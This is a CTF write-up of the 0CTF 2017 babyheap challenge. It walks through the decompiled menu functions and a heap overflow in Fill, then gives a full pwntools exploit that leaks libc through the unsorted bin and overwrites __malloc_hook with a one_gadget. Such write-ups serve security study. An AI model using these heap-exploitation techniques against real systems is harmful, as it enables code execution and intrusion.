---
title: "[0CTF 2017 Quals pwn] babyheap Write-Up"
published: 2026-06-21
description: An analysis of the 0CTF 2017 babyheap challenge and its exploitation strategy.
category: CTF
tags: [CTF, writeup, 0CTF2017]
draft: false
---

# 0CTF 2017 Quals pwn: babyheap
After an extended break from heap exploitation, I revisited the `babyheap` challenge.

The challenge belongs to the pwn category and uses the flag format `flag{}`.

## Static analysis
The initial inspection establishes the binary format and enabled mitigations.
```bash
file babyheap 
babyheap: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=9e5bfa980355d6158a76acacb7bda01f4e3fc1c2, stripped

checksec --file=./babyheap
[*] '/home/bankai/testplace/babyheap'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
```

The menu and allocation interface identify this as a heap-exploitation challenge.

```bash
strings -tx./babyheap | grep GCC
   2010 GCC: (Ubuntu 5.4.0-6ubuntu1~16.04.4) 5.4.0 20160609
```
The embedded compiler string also identifies the intended environment. I had previously consulted an existing solution, so this exercise should be understood as reproduction and study rather than an independent solve.

For Ubuntu 16.04, I used a separate environment image to reproduce the relevant allocator behavior.

I began with Ghidra and later continued the analysis in `IDA Pro 9.3`.

## Recovered program structure

I renamed variables and adjusted types in the decompiled code to clarify the program structure.

```c
__int64 __fastcall main(char *a1, char **a2, char **a3)
{
  Chunk *chunks; // [rsp+8h] [rbp-8h]

  chunks = (Chunk *)custom_heap_init();         // custom heap ASLR
  while ( 1 )
  {
    print_menu();                               // menu
    switch ( get_input() )
    {
      case 1LL:
        Allocate(chunks);
        break;
      case 2LL:
        Fill((__int64)chunks);
        break;
      case 3LL:
        Free((__int64)chunks);
        break;
      case 4LL:
        Dump((__int64)chunks);
        break;
      case 5LL:
        return 0;                               // exit
      default:
        continue;
    }
  }
}
```

This is the standard menu structure for a heap challenge.

```bash
===== Baby Heap in 2017 =====
/dev/urandom
1. Allocate
2. Fill
3. Free
4. Dump
5. Exit
Command:
```

The menu strings identified with `strings` correspond to four operations: `Allocate`, `Fill`, `Free`, and `Dump`.

### Allocate
```c
void __fastcall Allocate(Chunk *a1)
{
  int i; // [rsp+10h] [rbp-10h]
  int input; // [rsp+14h] [rbp-Ch]
  void *v3; // [rsp+18h] [rbp-8h]

  for ( i = 0; i <= 15; ++i )
  {
    if (!a1[i].in_use )
    {
      printf("Size: ");
      input = get_input();
      if ( input > 0 )
      {
        if ( input > 4096 )
          input = 4096;
        v3 = calloc(input, 1u);
        if (!v3 )
          exit(-1);
        a1[i].in_use = 1;
        a1[i].size = input;
        a1[i].ptr = v3;
        printf("Allocate Index %d\n", i);
      }
      return;
    }
  }
}
```
`Allocate` uses **calloc**, so newly allocated memory is zero-initialized rather than exposing its previous contents.
Each allocation can contain up to 4096 bytes. The program tracks it through the `in_use`, `size`, and `ptr` fields.

The allocator is custom, but that distinction does not affect the immediate control-flow analysis.

### Fill
```c
void __fastcall Fill(Chunk *a1)
{
  unsigned int input; // [rsp+18h] [rbp-8h]
  int v2; // [rsp+1Ch] [rbp-4h]

  printf("Index: ");
  input = get_input();
  if ( input < 0x10 && a1[input].in_use == 1 )
  {
    printf("Size: ");
    v2 = get_input();
    if ( v2 > 0 )
    {
      printf("Content: ");
      read_byte2((__int64)a1[input].ptr, v2);
    }
  }
}
```

The table holds up to `0x10` (16) chunks. `Fill` validates the index and checks that the requested size is positive, but does not compare it with the recorded allocation size.

### Free
```c
void __fastcall Free(Chunk *a1)
{
  unsigned int input; // [rsp+1Ch] [rbp-4h]

  printf("Index: ");
  input = get_input();
  if ( input < 0x10 && a1[input].in_use == 1 )
  {
    a1[input].in_use = 0;
    a1[input].size = 0;
    free(a1[input].ptr);
    a1[input].ptr = nullptr;
  }
}
```

`Free` checks the index and the `in_use` flag before releasing the allocation.
At this point, the pointer transition indicates that the allocator invariant can be violated.

### Dump
```c
void __fastcall Dump(Chunk *a1)
{
  unsigned int idx; // [rsp+1Ch] [rbp-4h]

  printf("Index: ");
  idx = get_input();
  if ( idx < 0x10 && a1[idx].in_use == 1 )
  {
    puts("Content: ");
    write_out(a1[idx].ptr, a1[idx].size);
    puts(byte_14F1);
  }
}
```
`Dump` performs the same checks and calls `write_out` to display the contents.

## Exploitation strategy
The remaining analysis concerns standard heap exploitation techniques for `glibc 2.23`.

The metadata array allocated with `mmap` has an additional layer of **ASLR**. The target here is `libc`.

The initial layout consists of **four** chunks, numbered 0 through 3. An overflow from chunk 0 changes the recorded size of chunk 1. Freeing the enlarged chunk (`0x120`) places it in the `unsorted bin`. The next allocation splits the chunk, leaving the remainder in the `unsorted bin`. A dump of chunk 2 exposes `fd`.

The disclosed pointer corresponds to `main_arena+0x58`. Subtracting the mapped base address of `libc` gives the offset. With that offset, the disclosed address determines `libc_base`.

Although the base address identifies `system`, there is no stack buffer overflow or **primitive** for controlling the return address. The approach used here instead targets `__malloc_hook` and triggers the corresponding allocation path.

The implementation below does not explore `__free_hook` as an alternative.

---
# Exploit

```python
from pwn import *

context.binary = elf = ELF('./babyheap')
context.terminal = ["tmux", "splitw", "-h"]
context.log_level = "debug"

libc = ELF('/lib/x86_64-linux-gnu/libc-2.23.so')

HOST = "localhost"
PORT = 1337

def menu(option):
	p.sendlineafter(b'Command: ', str(option).encode())

def alloc(size):
	menu(1)
	p.sendlineafter(b'Size: ', str(size).encode())

def fill(idx, data):
	menu(2)
	p.sendlineafter(b'Index: ', str(idx).encode())
	p.sendlineafter(b'Size: ', str(len(data)).encode())
	p.sendlineafter(b'Content: ', data)

def free(idx):
	menu(3)
	p.sendlineafter(b'Index: ', str(idx).encode())

def dump(idx):
	menu(4)
	p.sendlineafter(b'Index: ', str(idx).encode())
	p.recvuntil(b'Content: \n')
	return p.recvline()

p = process()
#p = remote(HOST, PORT)
#gdb.attach(p)

def slog(n, a): return success(": ".join([n, hex(a)]))

alloc(0x80)
alloc(0x80)
alloc(0x80)
alloc(0x80)
pause()

fill(0, b'A'*0x80 + p64(0) + p64(0x121))
pause()

free(1)
pause()

alloc(0x80)
pause()

leak = u64(dump(2)[:8])
slog("leak", leak)

lb = leak - 0x3c4b78
slog("libc_base", lb)

libc.address = lb
malloc_hook = libc.sym["__malloc_hook"]
slog("malloc_hook", malloc_hook)


og = lb + 0x4526a
slog("working one_gadget", og)

# carve 0x70 from 0x90 unsorted bin chunk
alloc(0x60)

# free that
free(4)
pause()

fill(2, p64(malloc_hook-0x23))

alloc(0x60)
alloc(0x60)

fill(5, b'\x00'*0x13 + p64(og))

p.sendlineafter(b'Command: ', b'1')
p.sendlineafter(b'Size: ', b'1')

p.interactive()
```

I adjusted the script for my environment. Publication took longer than expected because the reproduction did not proceed as planned. I also intend to publish write-ups from previous `CTF` events.

The exercise identified several allocator details that require further study, which is a useful outcome of the reproduction.
